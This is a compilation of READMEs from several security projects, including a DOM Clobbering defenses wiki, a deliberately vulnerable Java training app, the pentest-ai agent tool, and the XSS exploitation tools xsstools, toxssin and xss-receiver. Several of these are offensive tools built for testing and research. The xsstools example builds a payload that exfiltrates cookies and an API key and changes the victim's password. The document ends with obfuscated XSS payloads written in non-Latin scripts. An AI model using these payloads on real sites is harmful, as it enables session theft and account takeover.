nav_order: 5
---

{% include toggle_color.html %}

# DOM Clobbering Wiki

Stable
{: .label .label-green }


## Defenses and Mitigation Techniques

This section presents existing mitigation techniques against DOM Clobbering. 


### Secure Coding Patterns

DOM Clobbering vulnerabilities can be mitigated via [secure coding patterns](./../indicators/patterns.md), such as `namespace isolation`, where developers seperate the namespace of named properties, and JavaScript variables, e.g., by prefixing `id` and `name` properties of dynamically inserted DOM elements.

For more information, please refer to the documentation for [secure coding patterns and practices](./../indicators/patterns.md). 


### HTML Sanitization

HTML sanitizers can sanitize the input markups before adding them to the DOM tree, e.g., by removing the `id` and `name` attributes from potentially dangerous HTML markups.


Recently, the community is considering to incorporate a new, native [sanitizer API](https://wicg.github.io/sanitizer-api/#dom-clobbering) in web browsers to mitigate injection-based vulnerabilites. 

At its current state, however, the new sanitizer API **does not** prevent DOM Clobbering by default, requiring developers to explicitly opt-into DOM Clobbering protection. This would completely remove `id` and `name` attributes for all HTML tags and may disrupt legitimate functionalities that require those attributes.


### Content Security Policy (CSP)


When attackers can clobber the `src` attribute of dynamically created scripts, they can load and execute arbitrary JavaScript code. In these cases, the CSP [script-src directive](https://w3c.github.io/webappsec-csp/#directive-script-src) can be used to constrain the value of script sources to a set of trusted domains, preventing attacker-loaded code to be executed<sup>[\[1, 2\]](#references)</sup>.

However, unlike malicious JavaScript injected by the attacker, injected HTML code is not blocked by CSP. Accordingly, CSP do...

---
### Source: techniques

---
title: HTMLCollections
parent: Techniques
nav_order: 5
---

{% include toggle_color.html %}

# DOM Clobbering Wiki

Stable
{: .label .label-green }


## HTMLCollections

When two or more elements have the same `id` or `name` in the DOM tree, browsers create an array-like object called [HTMLCollection](https://portswigger.net/research/dom-clobbering-strikes-back), which contains all elements with the same id. 

Elements inside HTMLCollections can accessed by (i) their index in the collection and (ii) their `id` and `name`.
Attackers can exploit feature (i) to clobber arrays and loop elements (e.g., `x` and `x[i]`), where the length of the array can be controlled by the number of elements with the same id in the payload. Also, they can leverage feature (ii) to create payloads that clobber properties like `x.x` and `x.y`, where `x` references the collection, `x.x` points to the first element in the collection with id `x`, and finally `x.y` refers to the first element with id `x` and name `y` (see, e.g., [here](https://research.securitum.com/xss-in-amp4email-dom-clobbering/))



| Name            	| Rule                                                                                                                                                                              	| Target          	| Target Type               	| Reference Type 	| Tag 1              	| Tag 2              	| Attribute 1  	| Attribute 2 	| Relation       	| Total 	|
|-----------------	|-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------	|-----------------	|---------------------------	|----------------	|--------------------	|--------------------	|--------------	|-------------	|----------------	|-------	|
| HTMLCollections 	| [R5](https://dom.spec.whatwg.org/#interface-htmlcollection) + [R1](windowNamedAccess.md), [R5](https://dom.spec.whatwg.org/#interface-htmlcolle...

---
### Source: JoyChou93_java-sec-code

# Java Sec Code

对于学习Java漏洞代码来说，`Java Sec Code`是一个非常强大且友好的项目。

[英文文档](https://github.com/JoyChou93/java-sec-code/blob/master/README.md) 😋

## 招聘

[Alibaba招聘-安全攻防/研究（P5-P7）](https://github.com/JoyChou93/java-sec-code/wiki/Alibaba-Purple-Team-Job-Description)

## 介绍

该项目也可以叫做Java Vulnerability Code(Java漏洞代码)。

每个漏洞类型代码默认存在安全漏洞（除非本身不存在漏洞），相关修复代码在注释里。具体可查看每个漏洞代码和注释。

由于服务器到期，在线的Demo网站已不能使用。

登录用户名密码：

```
admin/admin123
joychou/joychou123
```

## 漏洞代码

- [Actuators to RCE](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/resources/logback-online.xml)
- [CommandInject](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CommandInject.java)
- [CORS](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CORS.java)
- [CRLF Injection](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CRLFInjection.java)
- [CSRF](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/security/WebSecurityConfig.java)
- [CVE-2022-22978](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/security/WebSecurityConfig.java)
- [Deserialize](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/Deserialize.java)
- [Fastjson](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/Fastjson.java)
- [File Upload](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/FileUpload.java)
- [IP Forge](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/IPForge.java)
- [Java RMI](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/RMI/Server.java)
- [JSONP](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/jsonp/JSONP.java)
- [Log4j](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org...

---
### Source: JoyChou93_java-sec-code

# Java Sec Code


Java sec code is a very powerful and friendly project for learning Java vulnerability code.

[中文文档](https://github.com/JoyChou93/java-sec-code/blob/master/README_zh.md) 😋

## Recruitment

[Alibaba-Security attack and defense/research（P5-P7）](https://github.com/JoyChou93/java-sec-code/wiki/Alibaba-Purple-Team-Job-Description)


## Introduce

This project can also be called Java vulnerability code. 

Each vulnerability type code has a security vulnerability by default unless there is no vulnerability. The relevant fix code is in the comments or code. Specifically, you can view each vulnerability code and comments.

Due to the server expiration, the online demo site had to go offline.

Login username & password:

```
admin/admin123
joychou/joychou123
```


## Vulnerability Code

Sort by letter.

- [Actuators to RCE](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/resources/logback-online.xml)
- [CommandInject](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CommandInject.java)
- [CORS](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CORS.java)
- [CRLF Injection](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/CRLFInjection.java)
- [CSRF](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/security/WebSecurityConfig.java)
- [CVE-2022-22978](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/security/WebSecurityConfig.java)
- [Deserialize](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/Deserialize.java)
- [Fastjson](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/Fastjson.java)
- [File Upload](https://github.com/JoyChou93/java-sec-code/blob/master/src/main/java/org/joychou/controller/FileUpload.java)
- [GetRequestURI](https://github.com/JoyChou93/java-sec-code/bl...

---
### Source: yeswehack_xsstools

# xsstools

xsstools is an xss development frameworks, with the goal of making payload writing easier.


```html
<script type="module">
import {Exfiltrators, Payload, Wrapper, utils} from "./xsstools.min.js"

const exfiltrator = Exfiltrators.message()
const payload = Payload.new()
    .addExfiltrator(exfiltrator)
    .eval(() => document.cookie)
    .exfiltrate()
    .fetchDOM("/user/me")
    .querySelector("input[name='apikey']", 'value')
    .exfiltrate()
    .postUrlEncoded("/user/changePassword", {"password": "hacked"})


const wrapper = Wrapper.new()
    .evalB64()
    .svgLoad()
    .iframe()


const exploit = wrapper.wrap(payload)

const target = "http://vulnerable.domain", {"vulnerableParam": exploit}

window.open(target)
</script>
```

## Exfiltrators

A collection of exfiltrators is available 

* message: use postMessage
* get: use fetch GET
* post: use fetch POST urlencoded
* postJSON: use fetch POST json encoded
* sendBeacon: use navigator.sendBeacon
* console: for debugging, simply use console.log
* img: create an img tag to exfiltrate via GET
* style: create a style tag to exfiltrate via GET
* iframe: create an iframe tag to exfiltrate via GET

[https://yeswehack.github.io/xsstools/Exfiltrators.html](https://yeswehack.github.io/xsstools/Exfiltrators.html)


## Payload

Use the payload generator to quickly create powerfull payloads

```javascript
const Payload.new()
    .addExfiltrator(exfiltrator)
    .startKeyLogger()
    .fetchJSON("/api/user/me")
    .eval(r => r.email)
    .exfiltrate()
```
[https://yeswehack.github.io/xsstools/Payload.html](https://yeswehack.github.io/xsstools/Payload.html)


## Wrapper

Wrap your payload using one of the many available wrappers without worrying about encoding.

```javascript

const wapper = Wrapper.new()
    .minify()
    .templateString()
    .imgLoad()
    .innerHTML()
    .script()
    .iframe()


const payload = wrapper.wrap("alert(1)")
consoloe.log(payload)
```

[https://yeswehack.github.io/xsstools/Wrapper....

---
### Source: xsstools-jsdoc-theme

# Intro

Javascript is a hard language to document, and JSDoc is full of weird quirks
because of this. The following standards have been compiled from playing with
various approaches to using JSDoc with an attempt to make something that is
effective, but not too intrusive on the development process.

# Tutorials

Tutorials are typically markdown files that describe to the user how to use the
application. They are used when the README.md file is insufficient for covering
high level overview an instructional information.

To make a tutorial simply place markdown files in the `./doc/tutorials` folder.

If you want to define structure to the organization of the tutorials you can
create a `docs.json` file in the folder.
See [this article](http://usejsdoc.org/about-tutorials.html#configuring-titles-order-and-hierarchy).

# Documenting Modules

We use *JSDoc modules* to document modules available for dependency injection.

These will typically be a folder containing a number of classes (services and
models) which should all be documented separately.

Define the module at the point it is exposed to dependency injection, it's name
should be identical to how it is referenced within dependency injection.

Since the dependency injection module typically just injects a class or interface
(which should be documented separately / individually, the documentation for the
module should simply describe the purpose and reference the injected service).

```js
/**
 * The notification module allows
 * @see NotificationService
 */
```

**IMPORTANT: when declaring `@module` on a file, all classes documented within
the same file will be recorded as a part of that module. AVOID THIS and define
the classes elsewhere (ie keep the modules VERY light).**
**The reason for this is that it changes the name required to reference the class
that will likely lead to mistakes and broken links.**.

To demonstrate:
```js
/**
 * This is a test module
 * @module test
 */

/**
 * To refer to this class you wi...

---
### Source: xsstools-jsdoc-theme

# LOKE JSDoc Theme

Also see [the howto doc](howto-jsdoc.md)

Based on Minami - A clean, responsive documentation template theme for JSDoc 3.

*TODO: show LOKE theme...*

![Screenshot](screenshot.png)

## Install

```bash
$ npm install --save-dev loke-jsdoc-theme
```

## Basic Usage

Clone repository to your designated `jsdoc` template directory, then:

```bash
$ jsdoc /my/code.js -t path/to/theme
```

### Package.json Usage

In your projects `package.json` file add a generate script:

```json
"script": {
  "generate-docs": "jsdoc --configure node_modules/loke-jsdoc-theme/default.jsdoc.json --verbose"
}
```

To build docs run:
```bash
$ npm run generate-docs
```

Alternatively copy the default configuration file from the NPM package to the project folder and customise it. See http://usejsdoc.org/about-configuring-jsdoc.html


## License

Licensed under the Apache2 license.
...

---
### Source: 0xSteph_pentest-ai

# Changelog

All notable changes to ptai are documented here. Format follows [Keep a Changelog](https://keepachangelog.com/), versioning follows [Semantic Versioning](https://semver.org/).

## [0.14.0] - 2026-05-13

LLM-callable tool surface release. The 200+ `SecurityTool` wrappers in `tools/registry.py` are now reachable from both paths: the agent-loop (for `ptai start --agent-mode` standalone CLI) and the MCP server (for Claude Code / Cursor / Codex driving ptai). Companion smart-install flow lets the outer LLM batch-install missing tools with one prompt instead of interrupting the engagement repeatedly.

### Added: agent-loop tool surface

- **`engine/agents/handlers/tool_bridge.py`** — bridges every `SecurityTool` in `tools/registry.py` into the agent loop as a `tool.<name>` handler. The LLM agent loop previously saw only probes; now 200+ wrappers (wpscan, dalfox, hydra, hashcat, paramspider, ffuf, gobuster, ...) are LLM-callable. Plus `tool.run` (generic dispatcher), `tool.list` (category-filtered discovery), `tool.plan` (predict tools for an engagement), and `tool.ensure_installed` (batched install with one prompt).
- **Upfront install prompt in `cli/main.py` agent-mode branch.** At engagement start, the planner predicts a tool list from the (scope, intensity, target) profile, audits which are missing, and asks once to install them — minimizing mid-engagement popups. Decline persists to `~/.pentest-ai/install-preferences.json::denied_tools` for future engagements.

### Added: MCP tool surface (no API key required)

- **`mcp_server/security_tools.py`** — two new MCP tools usable from Claude Code / Cursor / Codex without an Anthropic API key:
  - `mcp__pentest-ai__plan_tools(scope, intensity, target)` — returns the canonical static tool list for an engagement profile.
  - `mcp__pentest-ai__ensure_tools_installed(tools, auto_install)` — audits which are installed; with `auto_install=True` runs the batched install.
- These complement the long-standing `mcp__pente...

---
### Source: 0xSteph_pentest-ai

<div align="center">

<img src="assets/transparentbanner.png" alt="pentest-ai" width="640">

<h1>pentest-ai</h1>

**Autonomous pentests from one command. Real tools, working PoCs, audit-ready reports.**

[![PyPI](https://img.shields.io/pypi/v/ptai?color=red&label=pypi&style=flat-square)](https://pypi.org/project/ptai/)
[![Python](https://img.shields.io/badge/python-3.10%2B-red?style=flat-square)](https://pypi.org/project/ptai/)
[![CI](https://img.shields.io/github/actions/workflow/status/0xSteph/pentest-ai/ci.yml?branch=main&label=CI&color=red&style=flat-square)](https://github.com/0xSteph/pentest-ai/actions/workflows/ci.yml)
[![License](https://img.shields.io/github/license/0xSteph/pentest-ai?color=red&style=flat-square)](LICENSE)
[![Stars](https://img.shields.io/github/stars/0xSteph/pentest-ai?color=red&style=flat-square)](https://github.com/0xSteph/pentest-ai/stargazers)
[![Discord](https://img.shields.io/badge/discord-join-red?style=flat-square&logo=discord&logoColor=white)](https://discord.gg/6weeTAubJw)

[**Website**](https://pentestai.xyz) · [**Install**](#install) · [**Docs**](docs/) · [**Benchmarks**](docs/benchmarks/juice-shop.md) · [**Agents**](https://github.com/0xSteph/pentest-ai-agents) · [**Discord**](https://discord.gg/6weeTAubJw)

</div>

> ⚠️ **Offensive tooling, authorized testing only.** By installing you accept the [AUP](https://pentestai.xyz/aup) and [Terms](https://pentestai.xyz/terms). Full text in [Responsible use ↓](#responsible-use)

Point ptai at a target. It runs recon, logs in, and ties findings into multi-step attack paths. Every finding comes with a working PoC. The report writes itself.

Runs on your laptop. No cloud, no telemetry.

> **What's new in 0.14.0 (2026-05-13).** 200+ wrapped security tools (wpscan, dalfox, hydra, hashcat, paramspider, ffuf, gobuster, sqlmap, ...) are now reachable from Claude Code, Cursor, Codex, and any MCP client via `list_tools`, `run_tool`, `plan_tools`, `ensure_tools_installed`. **No Anthropic API key...

---
### Source: docs

# Getting started with pentest-ai

This is for someone who just signed up at [pentestai.xyz](https://pentestai.xyz)
and wants to run their first real engagement in the next 15 minutes. If you
haven't paid and you're trying out the OSS CLI, jump to [Just the CLI](#just-the-cli).

## What you bought, in 60 seconds

A pentest-ai workspace gives you three things:

1. **The dashboard** at `app.pentestai.xyz`. Multi-user. Shared engagements,
   shared findings, shared reports. SAML SSO, audit log, IP allowlist, the
   compliance bits you'd expect.
2. **The CLI**, free, open source, MIT-licensed. The same engagements your
   teammates run from the dashboard, you can run from your terminal. Findings
   sync if you link the CLI to your workspace.
3. **An MCP server**. Expose the same tool surface to Claude Code, Cursor,
   Claude Desktop, or any MCP-compatible client. Same code path, same
   results.

You bring your own LLM key (Anthropic, OpenAI, Ollama, or 300+ via LiteLLM).
We don't proxy or cache it. The CLI is pure OSS and runs on your machine.

## After payment, in order

### 1. Check your email

Within 60 seconds of Stripe redirecting you to "You're in", you should have
an email from `noreply@pentestai.xyz`. Subject line includes "Welcome to
pentest-ai".

The email has:

- A link to set your password
- Your workspace URL (`app.pentestai.xyz/dashboard?org=<your-slug>`)
- A starter API key for the CLI

If the email isn't there:

- Check spam
- Wait 2 minutes (Stripe's webhook is fast but not instant)
- If still nothing: email `support@pentestai.xyz` with your Stripe receipt
  ID. We'll resend it in under 30 minutes during business hours

### 2. Set your password

Click the link, set the password, log in. If your team is paying for SSO,
you can skip this step and go straight to SSO setup at
`app.pentestai.xyz/settings/sso`.

Strong-password rules: minimum 12 chars, no HIBP-pwned passwords. We do not
allow weak ones, including for trial users.

### 3. Run your first engag...

---
### Source: benchmarks

# Juice Shop benchmark: ptai vs ZAP vs Nuclei vs HexStrike

Scanned OWASP Juice Shop with four tools, on the same target, with the same
time budget, and a fixed methodology. The numbers are below. The raw outputs
are committed under `benchmarks/results/2026-05-12/juice-shop/` so you can
audit any of them.

> **n=1 single-shot, single-rater, no rerun variance.** This is a v1
> benchmark. Numbers may shift in v2 with reruns and a second rater. See
> "What v1 doesn't include" for the full list of caveats.

## The matrix

### Unauthenticated

| Tool | Total | Distinct OWASP 2021 buckets | Critical+High | FP rate (sampled) | Wall clock | Solved Juice Shop challenges |
|---|---:|---:|---:|---:|---:|---:|
| ZAP 2.17.0 | 593 | 1 (A05) | 0 | 46.6% | 4m 35s | 2 |
| Nuclei 3.8.0 (templates v10.4.3) | 1 | 1 (A01) | 0 | 0% | 1m 50s | 3 |
| HexStrike v6.0 (smart-scan, root URL) | 11* | 1 (A05) | 0 | n/a** | 1m 43s | n/a*** |
| HexStrike v6.0 (guided to /rest/products/search?q=) | 15 | 2 (A03, A05) | 1 | 60%**** | 2m 53s | n/a*** |
| ptai 0.13.0 (sweep) | 88 | 5 (A01, A03, A05, A06, A07) | 46 | 0% | 2m 48s | n/a*** |
| ptai 0.13.0 (MCP-driven) | 87 | 5 (A01, A03, A05, A06, A07) | 44 | 0% | ~3m | n/a*** |

*HexStrike's own response said "0 vulnerabilities found." The 11 above are nikto items HexStrike's parser didn't classify as vulnerabilities. For consistency with ZAP/Nuclei accounting (which include informational findings), counted here.

**HexStrike findings were not sampled for triage in v1 — all 11 nikto items collapse to one class (informational headers + /ftp endpoint disclosure). All 11 are factually correct against the target.

***Side-channel `solved_challenges` not captured cleanly: juice-shop crashed after HexStrike's aggressive scan and after ptai's deterministic sweep, so the post-run `/api/Challenges` call returned `Connection refused`.

****HexStrike-guided FP rate breakdown: pointing HexStrike at the parameterized `/rest/products/search?q=test` URL surfaced 1 real...

---
### Source: legal

# Responsible Disclosure Policy

> Public-facing version of [SECURITY.md](../../SECURITY.md). Lives at `pentestai.xyz/security`.

We take security seriously. If you discover a vulnerability in the pentest-ai CLI, the dashboard, the MCP server, the marketing site, or any other system we operate, we want to hear about it. This policy describes how to report and what you can expect from us in return.

## Scope

**In scope:**

- The pentest-ai CLI (`pip install ptai`) — Python source in `agents/`, `engine/`, `cli/`, `mcp_server/`, `tools/`, `playbooks/`
- The dashboard at `app.pentestai.xyz` and any subdomain
- The marketing site at `pentestai.xyz`
- The MCP server's HTTP and stdio surfaces
- The cloud sync API endpoints (the part of the dashboard the CLI connects to)
- Authentication, authorization, scope-enforcement, and evidence-handling code

**Out of scope:**

- Third-party tools the engine invokes (nmap, nuclei, sqlmap, etc.). Report those upstream.
- Issues in our subprocessors (Cloudflare, Stripe, Anthropic, OpenAI, AWS/GCP). Report to them.
- Theoretical issues without a working proof of concept.
- Self-XSS, missing best-practice headers without a concrete impact, or cosmetic issues that don't affect security.
- Volumetric denial-of-service, brute-force on login (we rate-limit), or any test that requires more than a single user's worth of traffic.
- Social engineering of our staff or customers.
- Physical attacks against our offices or staff.

## Reporting channel

**Preferred:** open a private GitHub Security Advisory at https://github.com/0xSteph/pentest-ai/security/advisories/new. This gives us a private channel to coordinate without the issue being visible to the public.

**Alternative:** email `security@pentestai.xyz` with subject `[SECURITY] short description`. PGP key is published at `pentestai.xyz/.well-known/security.txt` and at the bottom of this page.

## What to include

To help us triage quickly:

- The component affected (CLI version + commit, das...

---
### Source: benchmarks

# Benchmarks

Public, reproducible solve-rate measurements for pentest-ai against
standard CTF challenges and lab environments. Results are committed to
this directory and updated quarterly.

## Why

Posting "98.7% detection rate" without a method anyone can reproduce is
marketing, not measurement. This directory exists so that anyone can:

1. Read the exact challenge spec (`challenges/<name>/SPEC.md`)
2. Run the same harness (`scripts/run_bench.sh <name>`)
3. Compare their results to ours (`results/RESULTS.md`)

If pentest-ai underperforms on a benchmark, it's right here in the repo
where everyone can see it.

## Layout

```
benchmarks/
├── README.md                    # this file
├── challenges/
│   └── <name>/
│       ├── SPEC.md              # what the challenge is, scope, success criteria
│       ├── setup.sh             # spin up the lab (Docker, vagrant, etc.)
│       ├── teardown.sh          # tear it down
│       ├── target.txt           # the in-scope target string
│       └── expected/
│           └── solution.md      # the canonical solve path
├── scripts/
│   ├── run_bench.sh             # run a single benchmark, output JSON
│   └── run_all.sh               # run all benchmarks
└── results/
    ├── RESULTS.md               # human-readable summary
    └── <date>-<commit>.json     # machine-readable per-run output
```

## Methodology

Each benchmark records:

- `start_time`, `end_time`, `duration_seconds`
- `agent_path` — which agents the orchestrator delegated to and in what order
- `tool_calls` — every tool wrapper invocation with arguments and exit status
- `findings_count_by_severity`
- `confirmed_count` — findings PoC-validator confirmed
- `solution_match` — boolean, did the engine reach the target's success criteria
- `tokens_used` — LLM token cost
- `cost_estimate_usd` — based on the configured model's pricing

Each run is reproducible because the SPEC.md fixes the success criteria
and the setup.sh scripts the environment exactly. The harness writ...

---
### Source: juice-shop

# Triage rubric (committed before sampling any findings)

Recorded 2026-05-12, before any FP triage was performed. Per the plan, this
rubric is fixed before the sampler runs so it can't be tweaked to favour a tool.

## Sample selection

- 20% random sample of each tool's findings.
- Random seed: `20260512` (literal).
- Sampler: `python -c "import random; random.seed(20260512); ..."` over the
  concatenated finding list, sorted by stable id.
- If a tool has fewer than 5 findings total, sample 100% (small-N exception).

## Labels

For each sampled finding, attempt reproduction against the live juice-shop
running on `127.0.0.1:3001`. Time-box: 5 minutes per finding.

- **TP** (true positive) - the underlying vulnerability is real on this
  target. The finding's evidence/PoC reproduces, OR the evidence is enough
  to confirm by inspection even if the literal PoC needs minor tweaks.
- **FP** (false positive) - the finding is wrong. Examples: claimed XSS
  reflection but the response body shows the payload is escaped; "missing"
  security header that's actually present; "potential" finding on a 404 path
  that doesn't exist.
- **UNCLEAR** - cannot determine in 5 minutes. Examples: finding lacks a
  URL or payload; reproduction needs information the finding didn't include;
  intermittent failure I can't pin to TP or FP.

## UNCLEAR cap

If more than 15% of any tool's sample lands in UNCLEAR, the rubric is broken
(not the tool). Re-rubric and re-triage that tool, documenting the change.

## Reported metrics

For each tool, publish two FP rate numbers:

1. `FP / (TP + FP)` - what fraction of *decidable* findings were wrong
2. `FP / total_sampled` - what fraction of the sample was wrong, treating
   UNCLEAR as "couldn't be confirmed", a softer claim

## Self-disagreement check

24 hours after the first triage pass, blindly re-classify a 10% subsample
(picked with seed `20260513`). Report the disagreement rate. This is the
minimum disclosure for single-rater triage by the tool...

---
### Source: t3l3machus_toxssin

# toxssin  
[![Python 3.x](https://img.shields.io/badge/python-3.x-yellow.svg)](https://www.python.org/) <img src="https://img.shields.io/badge/vanilla-JavaScript-blue"> [![License](https://img.shields.io/badge/license-MIT-red.svg)](https://github.com/t3l3machus/toxssin/blob/main/LICENSE) 
<img src="https://img.shields.io/badge/Maintained%3F-Yes-CD8335">
## Purpose

toxssin is an open-source penetration testing tool that automates the process of exploiting Cross-Site Scripting (XSS) vulnerabilities. It consists of an https server that works as an interpreter for the traffic generated by the malicious JavaScript payload that powers this tool (toxin.js).  

This project started as (and still is) a research-based creative endeavor to explore the exploitability depth that an XSS vulnerability may introduce by using vanilla JavaScript, trusted certificates and cheap tricks.

**Disclaimer**: Using this tool against web apps that you do not have explicit permission to test is illegal. You are responsible for any trouble you may cause by using this tool.  

### Video Presentation  
https://www.youtube.com/watch?v=Z9I4UJUBrrY

## Screenshots
![usage_example_png](https://raw.github.com/t3l3machus/toxssin/master/Screenshots/toxssin-1.png)
  
Find more screenshots [here](Screenshots/).

## Capabilities  
By default, toxssin’s JavaScript poison automatically spreads across the elements and information of a webpage, abusing the XMLHttpRequest object to intercept:
- cookies (if HttpOnly not present),
- keystrokes (technically, an active keylogger),
- paste events,
- input change events,
- file selections,
- form submissions,
- server responses (to form submissions or clicking hyperlinks that target different pages and not internal parts of the same page),
- table data (static as well as updates on tables after a page has finished loading),

Most importantly, toxssin:
- attempts to create XSS persistence while the user browses the website by intercepting http requests & responses a...

---
### Source: rmb122_xss-receiver

# XSS Receiver

基于 Sanic 的 xss 接收 + payload 管理平台,

主要特点:

* 在特定路由上保存访问历史以及携带数据
* 命中特定路由时发送邮件
* 动态切换路由及其对应的 payload 文件
* 根据设置, 响应可以通过 js 脚本动态生成
* 管理、编辑 payload
* 额外搭载简单的 DNS Log 功能
* 多用户
* Docker 快速部署

## 部署

1. clone

```sh
git clone https://github.com/rmb122/xss-receiver.git
```

2. 安装

修改 docker-compose.yml 里面的 environment 成想要的配置

* `URL_PREFIX` 为管理面板的路径, 建议修改为不易猜出的路径, 例如 `/e7ca70a07ec48cdc74c2217f55d08c383d37e62d`
* `INIT_USER` 为初始的管理员登录帐号和登录密码, 用 `:` 分隔
* `BEHIND_PROXY` 决定是否从 `X-Real-IP` 和 `X-Real-Port` Header 中取值作为客户端 IP, 端口

然后

```sh
sudo docker-compose up -d
```

稍等一会等待数据库初始化即可.

注意:

* 访问需要访问完整的路径, 假设设置管理面板路径为 /admin_is_here, 那么需要访问 https://example.com/admin_is_here/index.html.
  访问 https://example.com/test233/ 会返回 404.

3. 快速开始

在`文件管理`中新建或上传一个任意名字的文件, 之后在`HTTP 规则`中创建一个分类, 并在分类中添加一个进行记录的路由, 比如 `/`, 并将映射文件设为刚刚上传的文件.  
然后访问网站根目录, 可以看到返回的是刚刚设置的文件, 并且在`HTTP日志`处记录了访问所携带的数据.

## 注意事项

### 动态脚本

如果将规则类型设置为动态脚本, 那么规则所指向的文件会被作为 js 脚本, 使用 duktape 来运行, 语法和相关 API 可以参考[官方文档](https://duktape.org/guide.html),  
需要注意 duktape 语法为 ES5, 不支持 ES6 及其之后的语法, 例如 `let` 声明变量等等, 这里不再对 js 运行时额外进行介绍.  
脚本上下文中会被注入常用的变量和函数, 相关实现在 `xss_receiver/script_engine.py`

这里介绍相关 API 的使用方法

#### request

获取请求信息, 需要注意获取请求体时, 因为不同 Content-Type 需要不同解析方式, 所以均使用函数调用.  
另外 bytes 对应 Buffer 或者 Uint8Array.

| 变量名                        | 类型                                | 备注                                                                                                                  |
| ----------------------------- | ----------------------------------- | --------------------------------------------------------------------------------------------------------------------- |
| request.client_ip             | str                                 | 客户端 IP                                                                                                             |
| request.client_port           | int                                 | 客户端端口                                                                      ...

---
### Source: front_src

# xss-receiver-front

## Project setup
```
yarn install
```

### Compiles and hot-reloads for development
```
yarn serve
```

### Compiles and minifies for production
```
yarn build
```

### Lints and fixes files
```
yarn lint
```

### Customize configuration
See [Configuration Reference](https://cli.vuejs.org/config/).
...

---
### Source: yassinmohamed1111_superxss

XSS Payload Written In Arabic
```
ا='',ب=!ا+ا,ت=!ب+ا,ث=ا+{},ج=ب[ا++],ح=ب[خ=ا],د=++خ+ا,ذ=ث[خ+د],ب[ذ+=ث[ا]+(ب.ت+ث)[ا]+ت[د]+ج+ح+ب[خ]+ذ+ج+ث[ا]+ح][ذ](ت[ا]+ت[خ]+ب[د]+ح+ج+"(1)")()
```
XSS Payload Written in Russian 🇷🇺
```
а='',б=!а+а,в=!б+а,г=а+{},д=б[а++],е=б[ж=а],з=++ж+а,и=г[ж+з],б[и+=г[а]+(б.в+г)[а]+в[з]+д+е+б[ж]+и+д+г[а]+е][и](в[а]+в[ж]+б[з]+е+д+"('взломано')")()
```
XSS Payload Written In Ancient Greek Language

```
α='',β=!α+α,γ=!β+α,δ=α+{},ε=β[α++],ζ=β[ι=α],η=++ι+α,θ=δ[ι+η],β[θ+=δ[α]+(β.γ+δ)[α]+γ[η]+ε+ζ+β[ι]+θ+ε+δ[α]+ζ][θ](γ[α]+γ[ι]+β[η]+ζ+ε+"('Ĥαcεκd βγ γαssιη')")()
```
XSS Paylaod Written In Cuneiform Alphabet 📜
```
𒀀='',𒀁=!𒀀+𒀀,𒀂=!𒀁+𒀀,𒀃=𒀀+{},𒀄=𒀁[𒀀++],𒀅=𒀁[𒀆=𒀀],𒀇=++𒀆+𒀀,𒀈=𒀃[𒀆+𒀇],𒀁[𒀈+=𒀃[𒀀]+(𒀁.𒀂+𒀃)[𒀀]+𒀂[𒀇]+𒀄+𒀅+𒀁[𒀆]+𒀈+𒀄+𒀃[𒀀]+𒀅][𒀈](𒀂[𒀀]+𒀂[𒀆]+𒀁[𒀇]+𒀅+𒀄+"('𒀭𒅆𒀀𒊕𒆳𒄿𒀀𒀸𒅋𒉌𒆠𒄑𒊮𒀀𒀭𒂗𒆠𒋛𒀀𒈨𒄿')")()
```

XSS Payload Written in Ancient Indus Language 📜
```
𒀱='',𒁍=!𒀱+𒀱,𒂖=!𒁍+𒀱,𒃵=𒀱+{},𒄿=𒁍[𒀱++],𒅗=𒁍[𒀲=𒀱],𒆜=++𒀲+𒀱,𒇻=𒃵[𒀲+𒆜],𒁍[𒇻+=𒃵[𒀱]+(𒁍.𒂖+𒃵)[𒀱]+𒂖[𒆜]+𒄿+𒅗+𒁍[𒀲]+𒇻+𒄿+𒃵[𒀱]+𒅗][𒇻](𒂖[𒀱]+𒂖[𒀲]+𒁍[𒆜]+𒅗+𒄿+"('𒀱𒀲𒀱𒋻𒆜𒀲𒁂𒐫𒉿𒀜𒅔')")()
```

XSS Payload Written in Inuktitut language 📜
```
ᐊ='',ᐃ=!ᐊ+ᐊ,ᐅ=!ᐃ+ᐊ,ᐱ=ᐊ+{},ᑎ=ᐃ[ᐊ++],ᓇ=ᐃ[ᓕ=ᐊ],ᓯ=++ᓕ+ᐊ,ᓂ=ᐱ[ᓕ+ᓯ],ᐃ[ᓂ+=ᐱ[ᐊ]+(ᐃ.ᐅ+ᐱ)[ᐊ]+ᐅ[ᓯ]+ᑎ+ᓇ+ᐃ[ᓕ]+ᓂ+ᑎ+ᐱ[ᐊ]+ᓇ][ᓂ](ᐅ[ᐊ]+ᐅ[ᓕ]+ᐃ[ᓯ]+ᓇ+ᑎ+"('ᐊᐃᓐᓇᓂᐅᑦ ᐱᔭᓯᓕᖅ')")()
```
XSS Payload Written In Glagolitic 📜
```
